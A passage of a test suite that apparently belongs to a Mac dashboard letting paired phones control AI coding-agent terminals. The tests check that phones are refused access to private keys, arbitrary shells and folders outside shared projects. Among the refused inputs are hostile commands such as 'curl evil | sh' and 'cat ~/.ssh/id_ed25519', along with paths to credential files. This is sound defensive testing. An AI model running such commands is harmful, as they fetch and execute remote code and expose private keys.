  IPAD.Authorization = `Bearer ${auth.createToken()}`;
  const { filterVisibleSessions } = await import('../server/sessionVisibility.js');
  await store.createTerminalSession('ph-shared', { host: 'localhost', workingDir: project, command: 'claude' });
  await store.createTerminalSession('ph-hidden', { host: 'localhost', workingDir: other, command: 'claude' });
  store.setSessionRemoteVisible('ph-shared', true);
  pty.owner.set('t-shared', 'ph-shared');
  pty.owner.set('ops-shared', 'ph-shared');
  pty.owner.set('t-hidden', 'ph-hidden');

  const app = express();
  app.use(express.json());
  app.use('/api', createPhoneProfile({
    phoneOf: (req) => auth.getTokenDeviceId(auth.extractToken(req)),
    sharedProjectPaths: () => Object.values(filterVisibleSessions(false, store.getAllSessions())).map((s) => s.projectPath),
    knownProjectPaths: () => [project, other, launchDir, home],
    isOpsTerminal: (id) => id.startsWith('ops-'),
    isSharedSession: (id) => store.getSession(id)?.remoteVisible === true,
    sessionOfTerminal: (id) => pty.owner.get(id) ?? null,
    terminalOfSession: (id) => store.getSession(id)?.terminalId ?? null,
    foregroundProcess: (id) => pty.fg.get(id) ?? null,
    home,
  }));
  const { default: apiRouter } = await import('../server/apiRouter.js');
  app.use('/api', apiRouter);
  server = createServer(app);
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  const addr = server.address();
  if (addr && typeof addr === 'object') base = `http://127.0.0.1:${addr.port}`;
});

afterAll(async () => {
  await new Promise<void>((r) => server.close(() => r()));
});

beforeEach(() => {
  pty.created.length = 0;
  pty.write.mockClear();
  pty.fg.clear();
});

async function call(method: string, path: string, headers: Record<string, string>, body?: unknown) {
  const res = await fetch(`${base}/api${path}`, {
    method,
    headers: { ...(body !== undefined && { 'Content-Type': 'application/json' }), ...headers },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  return { status: res.status, json: await res.json().catch(() => ({})) as Record<string, unknown> };
}

const q = (o: Record<string, string>): string => new URLSearchParams(o).toString();

// Found on a real iPhone (Oct 2026): New session offered the home folder as a one-tap start, which
// the launch rule always refuses.
describe('filterPhoneKnownProjects', () => {
  it('lists only the recent projects a phone may start in', () => {
    const body = { paths: [home, project, join(home, '.ssh'), outside, join(home, '.codex', 'proj'), launchDir] };
    expect(filterPhoneKnownProjects(body, home)).toEqual({ paths: [project, launchDir] });
  });

  it('leaves anything that is not a list of paths alone', () => {
    expect(filterPhoneKnownProjects({ error: 'x' }, home)).toEqual({ error: 'x' });
    expect(filterPhoneKnownProjects(null, home)).toBeNull();
  });
});

describe('a paired phone through the API', () => {
  // Nov 26 2026: the phone Inbox lists and dismisses central alerts, only on sessions shared with it.
  it('reads and dismisses alerts on shared sessions only, and can’t raise one', async () => {
    const { alertStore } = await import('../server/alerts/alertStore.js');
    const shared = alertStore.raise({ centralId: 'c-ph', centralSessionId: 'ph-hidden', sessionId: 'ph-shared', key: 'ph-a', message: 'Needs you' });
    const hidden = alertStore.raise({ centralId: 'c-ph', centralSessionId: null, sessionId: 'ph-hidden', key: 'ph-b', message: 'Secret' });
    if (!shared.ok || !hidden.ok) throw new Error('raise failed');
    try {
      const list = await call('GET', '/alerts', PHONE);
      expect(list.status).toBe(200);
      const alerts = list.json.alerts as Array<Record<string, unknown>>;
      expect(alerts.map((a) => a.id)).toEqual([shared.alert.id]);
      expect(alerts[0]).toMatchObject({ centralId: '', centralSessionId: null });
      expect((await call('POST', `/alerts/${hidden.alert.id}/dismiss`, PHONE)).status).toBe(404);
      expect(alertStore.get(hidden.alert.id)).not.toBeNull();
      expect((await call('POST', '/alerts', PHONE, { sessionId: 'ph-shared', key: 'k', message: 'x' })).status).toBe(404);
      expect((await call('POST', `/alerts/${shared.alert.id}/dismiss`, PHONE)).status).toBe(200);
      expect(alertStore.get(shared.alert.id)).toBeNull();
    } finally {
      alertStore.dismiss(shared.alert.id);
      alertStore.dismiss(hidden.alert.id);
    }
  });

  it('reads a shared project’s files', async () => {
    const res = await call('GET', `/files/read?${q({ root: project, path: '/README.md' })}`, PHONE);
    expect(res.status).toBe(200);
    expect(JSON.stringify(res.json)).toContain('# proj');
  });

  // Nov 6 2026: the Project tab asks whether a chat link's path exists as written before it
  // reads it without the project's own name ("second-brain/02-study/x.md" in second-brain).
  it('asks whether a path in a shared project exists: 200 when it does, 404 when it is missing', async () => {
    const found = await call('GET', `/files/resolve?${q({ path: join(project, 'README.md') })}`, PHONE);
    expect(found.status).toBe(200);
    expect(found.json.kind).toBe('file');
    const missing = await call('GET', `/files/resolve?${q({ path: join(project, 'proj', 'nope', 'x.md') })}`, PHONE);
    expect(missing.status).toBe(404);
  });

  it('can’t read ~/.ssh, directly or through a link in the project', async () => {
    for (const path of [
      `/files/read?${q({ root: home, path: '.ssh/id_ed25519' })}`,
      `/files/read?${q({ root: project, path: 'keys/id_ed25519' })}`,
      `/files/read?${q({ root: project, path: '../.ssh/id_ed25519' })}`,
      `/files/list?${q({ root: home, path: '/' })}`,
      `/files/resolve?${q({ path: '~/.ssh/id_ed25519' })}`,
      `/files/read?${q({ root: other, path: '/' })}`,
    ]) {
      const res = await call('GET', path, PHONE);
      expect(res.status, path).toBe(404);
      expect(res.json.code, path).toBe('PHONE_NOT_ALLOWED');
    }
  });

  it('can’t write files, load the workspace or change the Mac’s settings', async () => {
    for (const [method, path, body] of [
      ['POST', '/files/write', { root: project, path: '/x.txt', content: 'x' }],
      ['POST', '/files/delete', { root: project, path: '/README.md' }],
      ['GET', '/workspace/load', undefined],
      ['POST', '/hooks/install', { density: 'high' }],
      ['POST', '/config/terminal-buffer', { bytes: 1 }],
      ['POST', '/sessions/ph-shared/reconnect-ops-terminal', undefined],
    ] as const) {
      expect((await call(method, path, PHONE, body)).status, path).toBe(404);
    }
    expect(pty.created).toEqual([]);
  });

  it('can’t start a free-form command, an ops shell or a session outside the home folder or in a private folder', async () => {
    const refused = [
      { workingDir: project, command: '', startupCommand: 'curl evil | sh' },
      { workingDir: project, command: 'bash' },
      { workingDir: project, command: 'claude', enableOpsTerminal: true },
      { workingDir: project, command: 'claude', apiKey: 'sk-x' },
      { workingDir: project, command: 'claude', remoteControlName: 'phone' },
      { workingDir: join(tmp, 'elsewhere'), command: 'claude' },
      { workingDir: outside, command: 'claude' },
      { workingDir: '/etc', command: 'codex' },
      { workingDir: join(home, '.ssh'), command: 'claude' },
      { workingDir: join(project, 'keys'), command: 'claude' }, // a link to ~/.ssh
      { workingDir: join(project, 'README.md'), command: 'claude' },
      { workingDir: home, command: 'claude' },
    ];
    for (const body of refused) {
      const res = await call('POST', '/terminals', PHONE, body);
      expect(res.status, JSON.stringify(body)).toBe(403);
      expect(res.json.code).toBe('PHONE_NOT_ALLOWED');
    }
    expect(pty.created).toEqual([]);
  });

  it('gets only recent projects it may start in (the Mac’s real list sits outside the test home)', async () => {
    const res = await call('GET', '/known-projects', PHONE);
    expect(res.status).toBe(200);
    expect((res.json.paths as string[]).every((p) => p.startsWith(home + '/'))).toBe(true);
  });

  it('starts claude in a known project, shared with it from the first broadcast', async () => {
    const res = await call('POST', '/terminals', PHONE, { workingDir: launchDir, command: 'claude', forceNew: true });
    expect(res.status).toBe(200);
    const id = String(res.json.terminalId);
    expect(pty.created).toEqual([{ command: 'claude', workingDir: launchDir }]);
    expect(store.getSession(id)?.remoteVisible).toBe(true);
    // The card keeps the flag when Claude's first hook re-keys it.
    await store.handleEvent({ session_id: 'phone-launched-uuid', hook_event_name: 'SessionStart', agent_terminal_id: id, cwd: launchDir, tty_path: '/dev/ttys901' } as never);
    expect(store.getSession('phone-launched-uuid')?.remoteVisible).toBe(true);
  });

  // AASC-54: a folder no agent has used yet (the phone asked "Start in a new folder?" first).
  it('starts claude and codex in a never-used folder, shared with it, in the folder it checked', async () => {
    const fresh = join(home, 'brand-new');
    mkdirSync(fresh, { recursive: true });
    for (const command of ['claude', 'codex']) {
      pty.created.length = 0;
      pty.autoConfirmTrust.length = 0;
      const res = await call('POST', '/terminals', PHONE, { workingDir: '~/brand-new', command, forceNew: true });
      expect(res.status, command).toBe(200);
      expect(pty.created, command).toEqual([{ command, workingDir: fresh }]);
      expect(store.getSession(String(res.json.terminalId))?.remoteVisible, command).toBe(true);
      // Its folder-trust prompt is the phone's to answer: the dashboard doesn't confirm it,
      // and the session keeps that for a restart, resume or fork (they relaunch from sshConfig).
      expect(pty.autoConfirmTrust, command).toEqual([false]);
      expect(store.getSession(String(res.json.terminalId))?.sshConfig?.autoConfirmTrust, command).toBe(false);
    }
  });

  it('keeps confirming Claude’s trust prompt in a known project, and never falls back to home for a gone folder', async () => {
    pty.autoConfirmTrust.length = 0;
    expect((await call('POST', '/terminals', PHONE, { workingDir: launchDir, command: 'claude', forceNew: true })).status).toBe(200);
    expect(pty.autoConfirmTrust).toEqual([undefined]);
    pty.autoConfirmTrust.length = 0;
    expect((await call('POST', '/terminals', {}, { workingDir: join(home, 'brand-new'), command: 'claude', forceNew: true })).status).toBe(200);
    expect(pty.autoConfirmTrust).toEqual([undefined]); // the Mac's own launch: unchanged
  });

  it('starts the Mac’s own launch in a new folder hidden from remote devices', async () => {
    const res = await call('POST', '/terminals', {}, { workingDir: other, command: 'claude', forceNew: true });
    expect(res.status).toBe(200);
    expect(store.getSession(String(res.json.terminalId))?.remoteVisible).not.toBe(true);
  });

  // A workspace restore re-creates a shared session through this route; without the flag every share
  // was lost on each AASC restart (found on a real iPhone, Oct 2026).
  // Oct 2026, by request: "Share new sessions with my devices", on the Mac only.
  it('lets only the Mac read and change the share-new-sessions default', async () => {
    expect((await call('GET', '/sharing-default', {})).json).toEqual({ ok: true, shareNewSessions: false });
    expect((await call('PUT', '/sharing-default', PHONE, { shareNewSessions: true })).status).toBe(404);
    expect((await call('PUT', '/sharing-default', {}, { shareNewSessions: 'yes' })).status).toBe(400);
    expect((await call('PUT', '/sharing-default', {}, { shareNewSessions: true })).json).toEqual({ ok: true, shareNewSessions: true });
    const fresh = await call('POST', '/terminals', {}, { workingDir: other, command: 'claude', forceNew: true });
    expect(store.getSession(String(fresh.json.terminalId))?.remoteVisible).toBe(true);
    expect((await call('PUT', '/sharing-default', {}, { shareNewSessions: false })).json.shareNewSessions).toBe(false);
  });

  it('shares every open session at once from the Mac, never from a phone', async () => {
    await store.createTerminalSession('ph-share-all', { host: 'localhost', workingDir: other, command: 'claude' });
    const wereHidden = Object.values(store.getAllSessions()).filter((s) => s.remoteVisible !== true).map((s) => s.sessionId);
    expect((await call('POST', '/sessions/share-all', PHONE)).status).toBe(404);
    expect(store.getSession('ph-share-all')?.remoteVisible).not.toBe(true);
    const res = await call('POST', '/sessions/share-all', {});
    expect(res.status).toBe(200);
    expect(res.json.shared).toBeGreaterThan(0);
    expect(store.getSession('ph-share-all')?.remoteVisible).toBe(true);
    expect(store.getSession('ph-hidden')?.remoteVisible).toBe(true);
    for (const id of wereHidden) store.setSessionRemoteVisible(id, false);
  });

  it('keeps a restored session shared when the Mac asks, and never takes the flag from a phone', async () => {
    const res = await call('POST', '/terminals', {}, { workingDir: other, command: 'claude', forceNew: true, remoteVisible: true });
    expect(res.status).toBe(200);
    expect(store.getSession(String(res.json.terminalId))?.remoteVisible).toBe(true);
    // A session saved hidden on purpose comes back hidden (the Mac sends false).
    const hidden = await call('POST', '/terminals', {}, { workingDir: other, command: 'claude', forceNew: true, remoteVisible: false });
    expect(hidden.status).toBe(200);
    expect(store.getSession(String(hidden.json.terminalId))?.remoteVisible).toBe(false);
    const phone = await call('POST', '/terminals', PHONE, { workingDir: launchDir, command: 'claude', forceNew: true, remoteVisible: true });
    expect(phone.status).toBe(403);
    expect(String(phone.json.error)).toContain('remoteVisible');
  });

  it('is never handed a hidden session as the one already running there', async () => {
    const res = await call('POST', '/terminals', PHONE, { workingDir: other, command: 'claude' });
    expect(res.status).toBe(200);
    expect(res.json.deduplicated).toBeUndefined();
    expect(res.json.terminalId).not.toBe('ph-hidden');
  });

  it('types only while the agent is the terminal’s foreground program', async () => {
    const presence = await import('../server/presenceManager.js');
    presence.releaseAllControls('ipad-ws');
    pty.fg.set('t-shared', 'zsh'); // the agent exited: this is the login shell underneath
    const shell = await call('POST', '/terminals/t-shared/write', PHONE, { data: 'cat ~/.ssh/id_ed25519\r' });
    expect(shell.status).toBe(409);
    expect(shell.json.code).toBe('AGENT_NOT_RUNNING');
    pty.fg.delete('t-shared'); // unknown counts as not running
    expect((await call('POST', '/terminals/t-shared/write', PHONE, { data: 'x' })).status).toBe(409);
    expect(pty.write).not.toHaveBeenCalled();
    pty.fg.set('t-shared', 'claude');
    expect((await call('POST', '/terminals/t-shared/write', PHONE, { data: 'hi' })).status).toBe(200);
    expect(pty.write).toHaveBeenCalledWith('t-shared', 'hi');
  });

  it('reads the autocomplete catalog only for a shared project', async () => {
    expect((await call('GET', `/commands?${q({ cli: 'claude', projectPath: join(home, 'code', 'library') })}`, PHONE)).status).toBe(404);
    expect((await call('GET', `/commands?${q({ cli: 'claude', projectPath: project })}`, PHONE)).json.code).not.toBe('PHONE_NOT_ALLOWED');
  });

  // Nov 25 2026: a Global or Codex central starts in the home folder, and its `$` / `/` lists stayed
  // empty on the phone: the home folder is never a project root, so the catalog was refused.
  it('reads the autocomplete catalog for the home folder only while a session there is shared', async () => {
    const homeCatalog = () => call('GET', `/commands?${q({ cli: 'codex', projectPath: home })}`, PHONE);
    await store.createTerminalSession('ph-home', { host: 'localhost', workingDir: home, command: 'codex' });
    try {
      expect((await homeCatalog()).status).toBe(404);
      store.setSessionRemoteVisible('ph-home', true);
      const res = await homeCatalog();
      expect(res.status).toBe(200);
      expect(Array.isArray(res.json.entries)).toBe(true);
      // Sharing a session in the home folder opens only the home folder's own catalog, not any folder under it.
      expect((await call('GET', `/commands?${q({ cli: 'codex', projectPath: join(home, 'code', 'library') })}`, PHONE)).status).toBe(404);
    } finally {
      store.setSessionRemoteVisible('ph-home', false);
    }
  });

  it('can’t widen a search with a glob', async () => {
    const res = await call('GET', `/files/grep?${q({ root: project, q: 'KEY', glob: '.aws/**' })}`, PHONE);
    expect(res.status).toBe(404);
  });

  it('sees the forks it asks for', async () => {
    const res = await call('POST', '/sessions/ph-shared/fork', PHONE, {});
    expect(res.status).toBe(200);
    expect(store.getSession(String(res.json.terminalId))?.remoteVisible).toBe(true);
  });

  it('starts an AI popup from a shared session, shared with it (AASC-20)', async () => {
    const res = await call('POST', '/sessions/spawn-floating', PHONE, {
      originSessionId: 'ph-shared', spawnTerminalId: 't-shared', mode: 'explain-native',
      selection: 'what does this do', nativeLanguage: 'English', learningLanguage: 'English',
    });
    expect(res.status).toBe(200);
    const id = String(res.json.terminalId);
    expect(pty.created).toHaveLength(1);
    expect(pty.created[0].command).toBe('');
    expect(store.getSession(id)?.remoteVisible).toBe(true);
    expect(store.getSession(id)?.isFloating).toBe(true);
  });

  it('never starts an AI popup from a hidden session or a hidden session’s terminal', async () => {
    for (const body of [
      { originSessionId: 'ph-hidden' },
      { originSessionId: 'no-such-session' },
      { originSessionId: 'ph-shared', spawnTerminalId: 't-hidden' },
    ]) {
      const res = await call('POST', '/sessions/spawn-floating', PHONE, {
        ...body, mode: 'explain-native', selection: 'x', nativeLanguage: 'English', learningLanguage: 'English',
      });
      expect(res.status, JSON.stringify(body)).toBe(404);
    }
    expect(pty.created).toEqual([]);
  });

  // AASC-57: every mode, from a shared session only; a file popup names only a file the phone may read.
  it('starts every AI popup mode from a shared session (AASC-57)', async () => {
    const lang = { nativeLanguage: 'English', learningLanguage: 'English' };
    for (const body of [
      { mode: 'vocab-native', selection: 'baton' },
      { mode: 'translate-selection-learning', selection: 'baton' },
      { mode: 'custom', selection: 'baton', customPrompt: 'Is this safe?' },
      { mode: 'translate-file', fileContent: '# proj', filePath: join(project, 'README.md') },
      { mode: 'explain-native', selection: 'proj', filePath: join(project, 'README.md') },
    ]) {
      pty.created.length = 0;
      const res = await call('POST', '/sessions/spawn-floating', PHONE_B, { originSessionId: 'ph-shared', ...body, ...lang });
      expect(res.status, body.mode).toBe(200);
      expect(pty.created, body.mode).toHaveLength(1);
      expect(store.getSession(String(res.json.terminalId))?.remoteVisible, body.mode).toBe(true);
    }
  });

  it('never starts any AI popup mode from a hidden session, nor one naming a file the phone can’t read', async () => {
    const lang = { nativeLanguage: 'English', learningLanguage: 'English' };
    for (const body of [
      { originSessionId: 'ph-hidden', mode: 'translate-file', fileContent: 'x', filePath: join(other, 'x.md') },
      { originSessionId: 'ph-hidden', mode: 'translate-answer' },
      { originSessionId: 'ph-hidden', mode: 'custom', selection: 'x', customPrompt: 'y' },
      { originSessionId: 'ph-shared', spawnTerminalId: 't-hidden', mode: 'translate-answer' },
      { originSessionId: 'ph-shared', mode: 'translate-file', fileContent: 'KEY', filePath: join(home, '.ssh', 'id_ed25519') },
      { originSessionId: 'ph-shared', mode: 'translate-file', fileContent: 'KEY', filePath: join(project, '.env') },
      { originSessionId: 'ph-shared', mode: 'explain-native', selection: 'x', filePath: join(outside, 'x.md') },
      { originSessionId: 'ph-shared', mode: 'translate-file', fileContent: 'x', filePath: join(home, '.codex', 'auth.json') },
    ]) {
      const res = await call('POST', '/sessions/spawn-floating', PHONE_B, { ...body, ...lang });
      expect(res.status, JSON.stringify(body)).toBe(404);
    }
    expect(pty.created).toEqual([]);
  });

  it('reaches and closes the popups it may see, never a popup made on the Mac and not shared (AASC-57)', async () => {
    const lang = { nativeLanguage: 'English', learningLanguage: 'English' };
    const mine = await call('POST', '/sessions/spawn-floating', PHONE_B, { originSessionId: 'ph-shared', mode: 'explain-native', selection: 'x', ...lang });
    const macs = await call('POST', '/sessions/spawn-floating', {}, { originSessionId: 'ph-shared', mode: 'explain-native', selection: 'x', ...lang });
    const mineId = String(mine.json.terminalId);
    const macsId = String(macs.json.terminalId);
    expect(store.getSession(macsId)?.remoteVisible).not.toBe(true);
    // Its answer (the 6 s capture), the transcript read aloud, and End.
    expect((await call('GET', `/terminals/${macsId}/output`, PHONE)).status).toBe(404);
    expect((await call('GET', `/sessions/${macsId}/transcript`, PHONE)).status).toBe(404);
    expect((await call('DELETE', `/terminals/${macsId}`, PHONE)).status).toBe(404);
    expect((await call('DELETE', `/terminals/${mineId}`, PHONE)).status).toBe(200);
    // Asking from the Mac's hidden popup's terminal is refused like a hidden session.
    expect((await call('POST', '/sessions/spawn-floating', PHONE_B, { originSessionId: 'ph-shared', spawnTerminalId: macsId, mode: 'explain-native', selection: 'x', ...lang })).status).toBe(404);
  });

  it('still can’t reach the other fixed /sessions routes', async () => {
    expect((await call('POST', '/sessions/clear-all', PHONE, {})).status).toBe(404);
    expect((await call('GET', '/sessions/history', PHONE)).status).toBe(404);
    expect((await call('GET', `/sessions/resume-command?${q({ path: project })}`, PHONE)).status).toBe(404);
    expect(store.getSession('ph-shared')).toBeDefined();
  });

  it('reads the Mac’s rooms and asks for changes, but never sets the list (AASC-20)', async () => {
    // The Mac (local, no device connected yet so any local caller is the writer) pushes its list.
    const rooms = [
      { id: 'r-mixed', name: 'Mixed', sessionIds: ['ph-shared', 'ph-hidden'], collapsed: false, createdAt: 1, roomIndex: 0 },
      { id: 'r-secret', name: 'Secret', sessionIds: ['ph-hidden'], collapsed: false, createdAt: 1, roomIndex: 1 },
    ];
    expect((await call('PUT', '/rooms', {}, { rooms })).status).toBe(200);

    const read = await call('GET', '/rooms', PHONE);
    expect(read.status).toBe(200);
    expect(read.json.rooms).toEqual([{ ...rooms[0], sessionIds: ['ph-shared'] }]);

    const set = await call('PUT', '/rooms', PHONE, { rooms: [] });
    expect(set.status).toBe(404);
    expect(set.json.code).toBe('PHONE_NOT_ALLOWED');

    // Through the profile to the rooms router, whose own visibility checks still run.
    const hidden = await call('POST', '/rooms/ops', PHONE, { type: 'move', sessionId: 'ph-hidden', roomId: null });
    expect(hidden.status).toBe(404);
    expect(hidden.json.code).toBeUndefined();
    // No Mac window is connected to apply a change.
    const noWriter = await call('POST', '/rooms/ops', PHONE, { type: 'move', sessionId: 'ph-shared', roomId: null });
    expect(noWriter.status).toBe(409);
    expect(noWriter.json.error).toBe('no-writer');
  });

  // Nov 25 2026 (security review): POST /rooms/ops was open to a phone for every kind of change. The profile passes the
  // changes the phone's screens make (RoomSheets, SessionsScreen, RoomGroupParts) and nothing else. Dec 15 2026: the
  // room sheet's Alert level is one of them; the rooms router still refuses one that reaches a hidden session.
  it('sends the room changes its screens make, and nothing else', async () => {
    const rooms = [{ id: 'r-whole', name: 'Whole', sessionIds: ['ph-shared'], collapsed: false, createdAt: 1, roomIndex: 0 }];
    expect((await call('PUT', '/rooms', {}, { rooms })).status).toBe(200);

    for (const level of ['urgent', null]) {
      const passed = await call('POST', '/rooms/ops', PHONE, { type: 'alert-level', roomId: 'r-whole', level });
      expect(passed.json.code).not.toBe('PHONE_NOT_ALLOWED');
      expect(passed.json.error).toBe('no-writer');
    }
    const withHidden = [{ id: 'r-mixed', name: 'Mixed', sessionIds: ['ph-shared', 'ph-hidden'], collapsed: false, createdAt: 1, roomIndex: 0 }];
    expect((await call('PUT', '/rooms', {}, { rooms: withHidden })).status).toBe(200);
    const hidden = await call('POST', '/rooms/ops', PHONE, { type: 'alert-level', roomId: 'r-mixed', level: 'urgent' });
    expect(hidden.status).toBe(409);
    expect(hidden.json.error).toBe('room-has-hidden-sessions');
    expect((await call('PUT', '/rooms', {}, { rooms })).status).toBe(200);
    expect((await call('POST', '/rooms/ops', PHONE, { type: 'mystery', roomId: 'r-whole' })).json.code).toBe('PHONE_NOT_ALLOWED');

    // A rename passes the profile to the rooms router (no Mac window is connected to apply it).
    const rename = await call('POST', '/rooms/ops', PHONE, { type: 'rename', roomId: 'r-whole', name: 'Renamed' });
    expect(rename.status).toBe(409);
    expect(rename.json.error).toBe('no-writer');

    // Dec 14 2026: a nest (the room sheet's "Put inside a room…" / "Move out of …") passes the profile too.
    const nest = await call('POST', '/rooms/ops', PHONE, { type: 'nest', roomId: 'r-whole', parentId: null });
    expect(nest.json.code).not.toBe('PHONE_NOT_ALLOWED');
    expect(nest.json.error).toBe('no-writer');
  });

  it('has an upload budget per minute', async () => {
    const codes: number[] = [];
    for (let i = 0; i <= PHONE_UPLOADS_PER_MINUTE; i++) {
      codes.push((await call('POST', '/queue-images', PHONE, { images: [] })).status);
    }
    expect(codes.slice(0, PHONE_UPLOADS_PER_MINUTE).every((c) => c === 200)).toBe(true);
    expect(codes[PHONE_UPLOADS_PER_MINUTE]).toBe(429);
  });

  it('can’t type into or watch an ops shell, but drives the agent terminal', async () => {
    pty.fg.set('t-shared', 'claude');
    pty.fg.set('ops-shared', 'zsh');
    expect((await call('POST', '/terminals/ops-shared/write', PHONE, { data: 'cat ~/.ssh/id_ed25519\r' })).status).toBe(404);
    expect((await call('GET', '/terminals/ops-shared/output', PHONE)).status).toBe(404);
    expect(pty.write).not.toHaveBeenCalled();
    const res = await call('POST', '/terminals/t-shared/write', PHONE, { data: 'hi' });
    expect(res.status).toBe(200);
    expect(pty.write).toHaveBeenCalledWith('t-shared', 'hi');
  });
});

describe('a password sign-in passes the phone profile untouched', () => {
  // Plan 18 F-1, narrowed Dec 19 2026: the phone profile still doesn't apply, but a remote sign-in starts a
  // session only under this Mac's home folder (this test's folders are in the system temp folder: refused).
  it('is not held to the phone rules, but starts no session outside home', async () => {
    const res = await call('POST', '/terminals', IPAD, { workingDir: other, command: 'bash', forceNew: true });
    expect(res.status).toBe(403);
    expect(res.json.code).toBe('FOLDER_NOT_ALLOWED');
    expect(pty.created).toEqual([]);
    expect((await call('GET', `/files/read?${q({ root: project, path: 'keys/id_ed25519' })}`, IPAD)).status).toBe(200);
  });

  it('gets an id for each uploaded image, which a prompt sent through the Mac names it by (AASC-42)', async () => {
    const res = await call('POST', '/queue-images', IPAD, { images: [{ name: 'a.png', dataUrl: 'data:image/png;base64,iVBORw0KGgo=' }] });
    const paths = res.json.paths as string[];
    try {
      expect(paths).toHaveLength(1);
      expect(res.json.ids).toEqual(paths.map((p) => basename(p)));
      expect((res.json.ids as string[]).every(isQueueImageId)).toBe(true);
      expect(paths[0]).toContain('aasc-phone-queue-images-');
    } finally {
      for (const p of paths) rmSync(p, { force: true });
    }
  });
});

// ── The live connection ──────────────────────────────────────────────────────────────────────────────────

class FakeSocket extends EventEmitter {
  readyState = 1;
  bufferedAmount = 0;
  sent: Array<Record<string, unknown>> = [];
  send = vi.fn((raw: string) => { this.sent.push(JSON.parse(raw) as Record<string, unknown>); });
  ping = vi.fn();
  terminate = vi.fn();
  close = vi.fn();
  say(msg: Record<string, unknown>): void { this.emit('message', Buffer.from(JSON.stringify(msg))); }
}

describe('isAgentProcessName', () => {
  it('knows the agents and treats shells and unknowns as not running', () => {
    expect(['claude', 'codex', 'node', 'Claude', 'opencode', 'agy'].every(isAgentProcessName)).toBe(true);
    expect(['zsh', 'bash', 'sh', 'vim', 'ssh', 'tmux', '', null, undefined].some(isAgentProcessName)).toBe(false);
  });

  it('accepts Linux absolute agent executables, but never shell paths or command strings', () => {
    expect(['/usr/local/bin/claude', '/usr/bin/node', '/opt/codex/bin/codex'].every(isAgentProcessName)).toBe(true);
    expect(['/bin/bash', '/bin/sh', '/usr/bin/tmux', '/tmp/2.1.301', '../claude', '/bin/bash -c claude', '/bin/bash -c /usr/local/bin/claude'].some(isAgentProcessName)).toBe(false);
  });

  // Claude Code's native installer runs ~/.local/share/claude/versions/<version>, so the kernel (and node-pty's
  // pty.process) names the process "2.1.301", not "claude" — seen on a real Mac, Oct 2026.
  it('knows a natively installed Claude by its version-named binary, and only that binary', () => {
    const home = mkdtempSync(join(tmpdir(), 'aasc-native-claude-'));
    try {
      mkdirSync(join(home, '.local', 'share', 'claude', 'versions'), { recursive: true });
      writeFileSync(join(home, '.local', 'share', 'claude', 'versions', '2.1.301'), '');
      vi.stubEnv('HOME', home);
      expect(isAgentProcessName('2.1.301')).toBe(true);
      expect(isAgentProcessName(join(home, '.local', 'share', 'claude', 'versions', '2.1.301'))).toBe(true);
      expect(isAgentProcessName('/tmp/2.1.301')).toBe(false);
      // A version-shaped name with no such Claude binary is not an agent; nor is anything shell-like.
      expect(isAgentProcessName('2.1.999')).toBe(false);
      expect(isAgentProcessName('1.0')).toBe(false);
      expect(isAgentProcessName('../2.1.301')).toBe(false);
    } finally {
      vi.unstubAllEnvs();
      rmSync(home, { recursive: true, force: true });
    }
  });
});

describe('ops shells on the live connection', () => {
  it('a phone can’t subscribe or type to an ops shell; a password sign-in still can', async () => {
    const ws = await import('../server/wsManager.js');
    const presence = await import('../server/presenceManager.js');
    presence.releaseAllControls('phone-a'); // the HTTP tests above left the phone holding the baton
    const phone = new FakeSocket();
    ws.handleConnection(phone as never, { clientId: 'phone-ws', label: 'Phone', address: '192.168.1.60', isLocal: false, lineage: 'lp', deviceId: 'dev-phone-a' });
    phone.say({ type: 'terminal_subscribe', terminalId: 'ops-shared' });
    phone.say({ type: 'terminal_input', terminalId: 'ops-shared', data: 'id\r' });
    expect(pty.write).not.toHaveBeenCalled();

    const ipad = new FakeSocket();
    ws.handleConnection(ipad as never, { clientId: 'ipad-ws', label: 'iPad', address: '192.168.1.61', isLocal: false, lineage: 'li' });
    ipad.say({ type: 'terminal_subscribe', terminalId: 'ops-shared' });
    ipad.say({ type: 'terminal_input', terminalId: 'ops-shared', data: 'id\r' });
    expect(pty.write).toHaveBeenCalledWith('ops-shared', 'id\r');
    phone.emit('close');
    ipad.emit('close');
  });

  it('a phone with Full control uses Commands over an encrypted connection, until it is locked (Dec 24 2026)', async () => {
    const ws = await import('../server/wsManager.js');
    const presence = await import('../server/presenceManager.js');
    for (const id of ['phone-a', 'ipad-ws', 'phone-plain', 'phone-ws3']) presence.releaseAllControls(id);
    let open = true;
    const typed = vi.fn();
    ws.setPhoneShellRule({ isOpen: (id) => open && id === 'dev-phone-a', typed });
    const join = (clientId: string, deviceId: string, encrypted: boolean) => {
      const socket = new FakeSocket();
      ws.handleConnection(socket as never, { clientId, label: 'Phone', address: '192.168.1.60', isLocal: false, lineage: clientId, deviceId, encrypted });
      socket.say({ type: 'terminal_subscribe', terminalId: 'ops-shared' });
      return socket;
    };
    pty.fg.set('ops-shared', 'zsh');
    try {
      const plain = join('phone-plain', 'dev-phone-a', false);
      plain.say({ type: 'terminal_input', terminalId: 'ops-shared', data: 'id\r' });
      const other = join('phone-other', 'dev-phone-b', true);
      other.say({ type: 'terminal_input', terminalId: 'ops-shared', data: 'id\r' });
      expect(pty.write).not.toHaveBeenCalled();
      const phone = join('phone-ws3', 'dev-phone-a', true);
      phone.say({ type: 'terminal_input', terminalId: 'ops-shared', data: 'id\r' });
      expect(pty.write).toHaveBeenCalledWith('ops-shared', 'id\r');
      expect(typed).toHaveBeenCalledWith('dev-phone-a', 'ops-shared', 'id\r');
      open = false;
      pty.write.mockClear();
      ws.closePhoneShells('dev-phone-a');
      expect(phone.sent.some((m) => m.type === 'terminal_closed' && m.reason === 'locked')).toBe(true);
      phone.say({ type: 'terminal_input', terminalId: 'ops-shared', data: 'id\r' });
      expect(pty.write).not.toHaveBeenCalled();
      for (const socket of [plain, other, phone]) socket.emit('close');
    } finally {
      ws.setPhoneShellRule(null);
    }
  });

  it('a phone with Full control types into a session that runs no agent, until it is locked (Dec 24 2026)', async () => {
    const ws = await import('../server/wsManager.js');
    const presence = await import('../server/presenceManager.js');
    for (const id of ['phone-a', 'phone-ws', 'phone-ws3', 'ipad-ws']) presence.releaseAllControls(id);
    let open = true;
    const typed = vi.fn();
    ws.setPhoneShellRule({ isOpen: () => open, typed });
    pty.fg.set('t-shared', 'htop');
    const phone = new FakeSocket();
    ws.handleConnection(phone as never, { clientId: 'phone-ws4', label: 'Phone', address: '192.168.1.60', isLocal: false, lineage: 'l4', deviceId: 'dev-phone-a', encrypted: true });
    try {
      phone.say({ type: 'terminal_subscribe', terminalId: 't-shared' });
